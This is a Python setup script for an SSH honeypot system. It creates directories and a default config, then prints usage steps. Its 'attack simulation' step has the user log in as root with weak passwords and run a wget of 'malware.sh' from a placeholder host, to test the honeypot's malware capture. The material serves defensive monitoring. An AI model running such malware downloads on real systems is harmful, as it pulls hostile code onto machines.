#!/usr/bin/env python3
"""
Quick Start Script for Advanced Honeypot Network
Run this to get started quickly
"""

import os
import sys
import json

BANNER = """
╔══════════════════════════════════════════════════════════════╗
║                                                              ║
║   🍯 Advanced Honeypot Network - Quick Start                ║
║                                                              ║
║   AI-Powered Distributed Honeypot System                    ║
║                                                              ║
╚══════════════════════════════════════════════════════════════╝
"""

def check_requirements():
    """Check if requirements are installed"""
    print("[*] Checking requirements...")
    
    try:
        import asyncssh
        print("  ✓ asyncssh installed")
    except ImportError:
        print("  ✗ asyncssh not found")
        print("    Install: pip install asyncssh")
        return False
    
    try:
        import aiohttp
        print("  ✓ aiohttp installed")
    except ImportError:
        print("  ✗ aiohttp not found")
        print("    Install: pip install aiohttp")
        return False
    
    return True

def setup_directories():
    """Create necessary directories"""
    print("\n[*] Setting up directories...")
    
    dirs = [
        'data/malware',
        'data/signatures',
        'data/sessions',
        'config'
    ]
    
    for directory in dirs:
        os.makedirs(directory, exist_ok=True)
        print(f"  ✓ {directory}")

def create_default_config():
    """Create default configuration if not exists"""
    config_path = 'config/honeypot_config.json'
    
    if os.path.exists(config_path):
        print(f"\n[*] Config exists: {config_path}")
        return
    
    print(f"\n[*] Creating default config: {config_path}")
    
    config = {
        "platform": {
            "name": "Advanced Honeypot Network",
            "version": "1.0.0"
        },
        "logging": {
            "log_level": "INFO",
            "log_file": "data/honeypot.log"
        },
        "honeypots": [
            {
                "type": "ssh",
                "port": 2222,  # Non-privileged port for testing
                "bind_address": "0.0.0.0",
                "enabled": True
            }
        ],
        "threat_intel": {
            "enable_geolocation": True,
            "check_reputation": False
        },
        "alerts": {
            "enabled": True,
            "min_threat_level": 2,
            "channels": {
                "console": {"enabled": True},
                "file": {"enabled": True, "path": "data/alerts.log"}
            }
        }
    }
    
    with open(config_path, 'w') as f:
        json.dump(config, f, indent=2)
    
    print("  ✓ Default config created")

def show_instructions():
    """Show usage instructions"""
    print("""
╔══════════════════════════════════════════════════════════════╗
║   Setup Complete! Here's how to use it:                     ║
╚══════════════════════════════════════════════════════════════╝

1️⃣  Test SSH Honeypot (Standalone):
   
   python honeypots/ssh_honeypot.py
   
   Then connect:
   ssh root@localhost -p 2222
   Password: root, 123456, or admin

2️⃣  Run Full System:
   
   python core/manager.py
   
   (Requires root for port 22, or use port 2222 for testing)

3️⃣  Test Attack Simulation:
   
   ssh root@localhost -p 2222
   > ls
   > whoami  
   > wget http://example.com/malware.sh
   > exit

4️⃣  View Captured Data:
   
   - Sessions: data/sessions/
   - Malware:  data/malware/
   - Alerts:   data/alerts.log
   - YARA:     data/signatures/

5️⃣  Configure:
   
   Edit: config/honeypot_config.json
   
   - Enable/disable services
   - Change ports
   - Setup email/Telegram alerts
   - Add API keys for threat intel

⚠️  IMPORTANT:
   - Only deploy on networks you own
   - Ensure proper isolation
   - Monitor for abuse
   - Review data regularly

📚 Documentation: README.md

🚀 Ready to catch some hackers!
""")

def main():
    """Main setup function"""
    print(BANNER)
    
    # Check requirements
    if not check_requirements():
        print("\n[!] Please install requirements:")
        print("    pip install -r requirements.txt")
        sys.exit(1)
    
    # Setup
    setup_directories()
    create_default_config()
    
    # Show instructions
    show_instructions()

if __name__ == "__main__":
    main()
